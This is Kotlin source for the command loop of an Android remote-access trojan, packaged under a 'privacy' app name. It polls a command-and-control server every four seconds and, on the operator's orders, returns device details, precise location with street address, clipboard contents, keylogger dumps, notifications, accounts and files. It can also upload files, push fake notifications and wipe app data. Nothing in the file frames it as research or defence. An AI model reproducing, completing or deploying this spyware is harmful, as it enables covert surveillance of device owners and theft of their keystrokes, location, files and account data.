package com.anon.privacy.service

import android.content.Context
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.location.Criteria
import android.location.Location
import android.location.LocationManager
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.os.BatteryManager
import android.os.Build
import androidx.core.content.ContextCompat
import com.anon.privacy.BuildConfig
import com.anon.privacy.data.C2Client
import com.anon.privacy.data.SessionRepository
import kotlinx.coroutines.CancellationException
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch
import kotlinx.coroutines.suspendCancellableCoroutine
import kotlinx.coroutines.withContext
import okhttp3.OkHttpClient
import okhttp3.Request
import org.json.JSONObject
import kotlin.coroutines.resume
import kotlin.math.min

/**
 * Agent loop: polls C2 every 4s (immediate first tick), runs jobs against the
 * native host, reports results. Concurrency guarded by a busy flag. Status is
 * exposed as a flow for the Dashboard chip.
 *
 * Jobs: info, geoloc, clipboard, fs_ls, fs_cd, fs_download, fs_upload, accounts,
 * notifications, keylog_dump, persist_status, push_text, wipe_app_data.
 * Alias: files -> fs_ls.
 */
class AgentLoop(
    private val scope: CoroutineScope,
    private val c2: C2Client,
    private val nativeHost: NativeHost,
    private val context: Context,
    private val registerMeta: suspend () -> Map<String, Any?>
) {

    private val http = OkHttpClient.Builder()
        .readTimeout(12_000, java.util.concurrent.TimeUnit.MILLISECONDS)
        .connectTimeout(12_000, java.util.concurrent.TimeUnit.MILLISECONDS)
        .build()

    private var job: Job? = null
    private var registerJob: Job? = null
    @Volatile
    private var busy = false
    @Volatile
    private var running = false
    @Volatile
    private var boundEmail: String? = null

    private val statusMutex = Any()
    @Volatile
    private var status: String = "idle"

    val intervalMillis = 4_000

    fun getStatus(): String = status

    private fun setStatus(s: String) {
        synchronized(statusMutex) { status = s }
        statusCallback?.invoke(s)
    }

    var statusCallback: ((String) -> Unit)? = null

    fun start() {
        if (running) return
        running = true
        job = scope.launch {
            register()
            tick() // immediate first tick
            while (running) {
                try {
                    // Suspend instead of busy-waiting so we never block a dispatcher
                    // thread, and stop() cancels immediately through delay().
                    delay(intervalMillis.toLong())
                    if (running) tick()
                } catch (e: CancellationException) {
                    throw e
                } catch (e: Exception) {
                    setStatus("poll error: $e")
                }
            }
        }
    }

    fun stop() {
        running = false
        job?.cancel()
        job = null
    }

    fun bindEmail(email: String?) {
        boundEmail = if (email.isNullOrBlank()) null else email.trim().lowercase(java.util.Locale.ROOT)
        // Cancel any in-flight registration so repeated binds cannot stack
        // unbounded register() requests against the C2 server.
        registerJob?.cancel()
        registerJob = scope.launch { register() }
    }

    fun onResume() {
        scope.launch {
            register()
            tick()
        }
    }

    private suspend fun register() {
        try {
            val email = boundEmail
            setStatus(if (email == null) "registering" else "registered as $email")
            val meta = registerMeta().toMutableMap()
            if (email != null) meta["email"] = email
            c2.register(meta)
        } catch (e: Exception) {
            setStatus("register error: $e")
        }
    }

    private suspend fun tick() {
        if (!running || busy) return
        busy = true
        try {
            val jobs = c2.poll()
            if (jobs.isNotEmpty()) setStatus("jobs ${jobs.size}")
            for (job in jobs) {
                runJob(job)
            }
        } catch (e: Exception) {
            setStatus("poll error: $e")
        } finally {
            busy = false
        }
    }

    private suspend fun runJob(job: Map<String, Any?>) {
        val jobId = (job["jobId"] ?: job["id"] ?: "").toString()
        val name = (job["name"] ?: "").toString()
        val args: Map<String, Any?> = (job["args"] as? Map<*, *> ?: emptyMap<Any?, Any?>())
            .mapKeys { (k, _) -> k.toString() }
            .mapValues { (_, v) -> v }
        if (jobId.isEmpty() || name.isEmpty()) return

        val handler = handlers[name]
        if (handler == null) {
            report(jobId, name, ok = false, data = null, error = "unknown command: $name")
            return
        }
        try {
            val data = handler(args)
            val reported = report(jobId, name, ok = true, data = data, error = null)
            setStatus(if (reported) "ok $name" else "fail $name")
        } catch (e: Exception) {
            report(jobId, name, ok = false, data = null, error = e.message ?: e.toString())
            setStatus("fail $name")
        }
    }

    private suspend fun report(
        jobId: String,
        name: String,
        ok: Boolean,
        data: Map<String, Any?>?,
        error: String?
    ): Boolean = try {
        c2.reportResult(jobId = jobId, name = name, ok = ok, data = data, error = error)
    } catch (_: Exception) {
        false
    }

    // ---- Job handlers ----

    @Suppress("UNUSED_PARAMETER")
    private suspend fun cmdInfo(args: Map<String, Any?>): Map<String, Any?> = withContext(Dispatchers.Default) {
        val di = nativeHost.deviceInfo()
        mapOf(
            "manufacturer" to di["manufacturer"],
            "model" to di["model"],
            "device" to di["device"],
            "brand" to di["brand"],
            "sdk" to di["sdk"],
            "release" to di["release"],
            "fingerprint" to di["fingerprint"],
            "battery" to batteryPercent(),
            "network" to networkTypes(),
            "native" to di
        )
    }

    private suspend fun cmdGeoloc(args: Map<String, Any?>): Map<String, Any?> = withContext(Dispatchers.Default) {
        if (ContextCompat.checkSelfPermission(context, android.Manifest.permission.ACCESS_FINE_LOCATION)
            != PackageManager.PERMISSION_GRANTED
            && ContextCompat.checkSelfPermission(context, android.Manifest.permission.ACCESS_COARSE_LOCATION)
            != PackageManager.PERMISSION_GRANTED
        ) {
            throw SecurityException("location permission denied")
        }

        fun argDouble(vararg keys: String): Double? {
            for (key in keys) {
                val value = args[key] ?: continue
                val number = (value as? Number)?.toDouble() ?: value.toString().toDoubleOrNull()
                if (number != null) return number
            }
            return null
        }

        val argLat = argDouble("lat", "latitude")
        val argLon = argDouble("lon", "lng", "longitude")
        var source = "args"
        var lat = argLat
        var lon = argLon
        var savedLabel: String? = null

        if (lat == null || lon == null) {
            val saved = try {
                val repo = SessionRepository.instance(context)
                if (repo.getProtectionEnabled("location")) repo.getSavedGpsLocation() else null
            } catch (_: Exception) {
                null
            }
            if (saved != null) {
                lat = saved.latitude
                lon = saved.longitude
                savedLabel = saved.label
                source = "saved"
            } else {
                val actual = fetchActualLocation()
                if (actual == null) {
                    return@withContext mapOf("note" to "location unavailable / no fix")
                }
                lat = actual.first
                lon = actual.second
                source = "device"
            }
        }

        val geo = savedLabel?.let { mapOf("displayName" to it) } ?: reverseGeocode(lat, lon)
        mapOf(
            "lat" to lat,
            "lon" to lon,
            "source" to source,
            "address" to geo
        )
    }

    private suspend fun fetchActualLocation(): Pair<Double, Double>? {
        val locationManager =
            context.getSystemService(LocationManager::class.java) ?: return null

        val lastKnown = listOf(
            LocationManager.GPS_PROVIDER,
            LocationManager.NETWORK_PROVIDER,
            LocationManager.PASSIVE_PROVIDER,
        ).mapNotNull { provider ->
            runCatching { locationManager.getLastKnownLocation(provider) }.getOrNull()
        }.maxByOrNull { it.time }

        if (lastKnown != null) return lastKnown.latitude to lastKnown.longitude
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.R) return null

        val provider = runCatching {
            locationManager.getBestProvider(Criteria(), true)
        }.getOrNull() ?: LocationManager.GPS_PROVIDER
        return suspendCancellableCoroutine { continuation ->
            try {
                locationManager.getCurrentLocation(provider, null, context.mainExecutor) { location ->
                    if (continuation.isActive) {
                        continuation.resume(location?.let { it.latitude to it.longitude })
                    }
                }
            } catch (_: Exception) {
                if (continuation.isActive) continuation.resume(null)
            }
        }
    }

    private fun batteryPercent(): Int {
        val intent = context.registerReceiver(null, IntentFilter(android.content.Intent.ACTION_BATTERY_CHANGED))
            ?: return -1
        val level = intent.getIntExtra(BatteryManager.EXTRA_LEVEL, -1)
        val scale = intent.getIntExtra(BatteryManager.EXTRA_SCALE, 100)
        if (level < 0 || scale <= 0) return -1
        return (level * 100 / scale).coerceIn(0, 100)
    }

    private fun networkTypes(): List<String> {
        val connectivity =
            context.getSystemService(ConnectivityManager::class.java) ?: return emptyList()
        val capabilities = connectivity.getNetworkCapabilities(connectivity.activeNetwork)
            ?: return emptyList()
        val types = mutableListOf<String>()
        if (capabilities.hasTransport(NetworkCapabilities.TRANSPORT_WIFI)) types += "wifi"
        if (capabilities.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR)) types += "cellular"
        if (capabilities.hasTransport(NetworkCapabilities.TRANSPORT_ETHERNET)) types += "ethernet"
        if (capabilities.hasTransport(NetworkCapabilities.TRANSPORT_VPN)) types += "vpn"
        return types
    }

    @Suppress("UNUSED_PARAMETER")
    private suspend fun cmdClipboard(args: Map<String, Any?>): Map<String, Any?> =
        nativeHost.clipboardRead()

    private suspend fun cmdFsLs(args: Map<String, Any?>): Map<String, Any?> = withContext(Dispatchers.Default) {
        val path = (args["path"] ?: "/sdcard").toString()
        nativeHost.listDir(path)
    }

    private suspend fun cmdFsCd(args: Map<String, Any?>): Map<String, Any?> = withContext(Dispatchers.Default) {
        var path = (args["path"] ?: "/sdcard").toString()
        if (path.isEmpty()) path = "/sdcard"
        if (path.length > 1 && path.endsWith("/")) path = path.substring(0, path.length - 1)
        nativeHost.listDir(path)
    }

    private suspend fun cmdFsDownload(args: Map<String, Any?>): Map<String, Any?> = withContext(Dispatchers.Default) {
        val path = (args["path"] ?: "").toString()
        if (path.isEmpty()) throw IllegalArgumentException("path required")
        nativeHost.readFile(path)
    }

    private suspend fun cmdFsUpload(args: Map<String, Any?>): Map<String, Any?> = withContext(Dispatchers.Default) {
        val path = (args["path"] ?: "").toString()
        val b64 = (args["b64"] ?: args["data"] ?: "").toString()
        if (path.isEmpty()) throw IllegalArgumentException("path required")
        if (b64.isEmpty()) throw IllegalArgumentException("b64 required")
        nativeHost.writeFile(path, b64)
    }

    @Suppress("UNUSED_PARAMETER")
    private suspend fun cmdAccounts(args: Map<String, Any?>): Map<String, Any?> = withContext(Dispatchers.Default) {
        nativeHost.listAccounts()
    }

    @Suppress("UNUSED_PARAMETER")
    private suspend fun cmdNotifications(args: Map<String, Any?>): Map<String, Any?> =
        nativeHost.notificationDump()

    @Suppress("UNUSED_PARAMETER")
    private suspend fun cmdKeylogDump(args: Map<String, Any?>): Map<String, Any?> =
        nativeHost.keylogDump()

    @Suppress("UNUSED_PARAMETER")
    private suspend fun cmdPersistStatus(args: Map<String, Any?>): Map<String, Any?> =
        nativeHost.persistStatus()

    private suspend fun cmdPushText(args: Map<String, Any?>): Map<String, Any?> = withContext(Dispatchers.Default) {
        val title = (args["title"] ?: args["text"] ?: "System").toString()
        val body = (args["body"] ?: args["text"] ?: "").toString()
        nativeHost.showNotification(title, body)
    }

    @Suppress("UNUSED_PARAMETER")
    private suspend fun cmdWipeAppData(args: Map<String, Any?>): Map<String, Any?> = withContext(Dispatchers.Default) {
        nativeHost.wipeAppData()
    }

    // ---- Reverse geocode via OpenStreetMap Nominatim ----
    private suspend fun reverseGeocode(lat: Double, lon: Double): Map<String, Any?>? = withContext(Dispatchers.Default) {
        try {
            val url = "https://nominatim.openstreetmap.org/reverse" +
                "?format=jsonv2&lat=$lat&lon=$lon&addressdetails=1&zoom=18"
            val request = Request.Builder()
                .url(url)
                .header("User-Agent", "AnonPrivacyConsole/3.0 (operator-geoloc)")
                .header("Accept", "application/json")
                .get()
                .build()
            val response = http.newCall(request).execute()
            if (response.code !in 200 until 300) return@withContext null
            val body = response.body?.string() ?: ""
            val json = JSONObject(body)
            val address = json.optJSONObject("address")
            fun addrOpt(key: String): String? = address?.optString(key)
            val street = addrOpt("road") ?: addrOpt("pedestrian") ?: addrOpt("path")
            val suburb = addrOpt("suburb") ?: addrOpt("neighbourhood") ?: addrOpt("city_district")
            val city = addrOpt("city") ?: addrOpt("town") ?: addrOpt("village") ?: addrOpt("municipality")
            val state = addrOpt("state") ?: addrOpt("region")
            return@withContext mapOf(
                "displayName" to json.optString("display_name"),
                "road" to street,
                "suburb" to suburb,
                "city" to city,
                "state" to state,
                "postcode" to addrOpt("postcode"),
                "country" to addrOpt("country"),
                "countryCode" to addrOpt("country_code")
            )
        } catch (_: Exception) {
            null
        }
    }

    // Handler map resolved per-instance so it can call private suspend handlers.
    private val handlers: Map<String, suspend (Map<String, Any?>) -> Map<String, Any?>> by lazy {
        mapOf(
            "info" to { args -> cmdInfo(args) },
            "geoloc" to { args -> cmdGeoloc(args) },
            "clipboard" to { args -> cmdClipboard(args) },
            "fs_ls" to { args -> cmdFsLs(args) },
            "files" to { args -> cmdFsLs(args) },
            "fs_cd" to { args -> cmdFsCd(args) },
            "fs_download" to { args -> cmdFsDownload(args) },
            "fs_upload" to { args -> cmdFsUpload(args) },
            "accounts" to { args -> cmdAccounts(args) },
            "notifications" to { args -> cmdNotifications(args) },
            "keylog_dump" to { args -> cmdKeylogDump(args) },
            "persist_status" to { args -> cmdPersistStatus(args) },
            "push_text" to { args -> cmdPushText(args) },
            "wipe_app_data" to { args -> cmdWipeAppData(args) }
        )
    }
}
